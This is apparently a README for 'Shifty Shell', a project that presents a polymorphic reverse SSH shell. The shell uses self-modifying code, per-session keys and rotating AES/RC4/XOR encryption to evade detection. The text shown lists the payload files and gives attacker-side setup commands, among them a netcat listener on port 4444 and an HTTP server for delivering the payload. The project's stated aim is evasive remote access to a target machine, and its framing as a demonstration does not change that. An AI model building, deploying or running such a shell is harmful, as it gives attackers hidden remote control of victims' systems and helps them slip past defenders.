# 🐚 Shifty Shell – Polymorphic Reverse SSH Shell

## Overview

This project demonstrates a polymorphic reverse SSH shell that uses self-modifying code and dynamic encryption techniques to evade detection. It features per-session key generation, multi-algorithm encryption switching, and behavior-changing self-regeneration.

---

## Features

- ✅ **Reverse SSH shell** connection from target to attacker (Kali ↔ Ubuntu)
- 🔐 **Polymorphic encryption**: AES / RC4 / XOR
- 🔁 **Dynamic key generation** every session
- 🧬 **Self-modifying code**: the shell rewrites itself with a new form each time
- 🔄 **Encryption algorithm rotation**
- 📦 Base64 encoding for compatibility
- 📡 Ready for static, dynamic, and network analysis

---

## Files

| File                | Description                                    |
|---------------------|------------------------------------------------|
| `encryptor.py`      | Generator that creates `shell_encrypted.py`   |
| `payload.py`        | Reverse shell script                          |
| `shell_encrypted.py`| Polymorphic, self-modifying encrypted shell   |
| `README.md`         | Documentation and explanation                 |
| `requirements.txt`  | Python dependencies (optional)                |

---

## Setup Instructions

### On Kali (Attacker):

```bash
# Install dependencies
pip install pycryptodome arc4

# Run listener
nc -lvnp 4444

# Start HTTP server to deliver payload
python3 -m http.server 8000
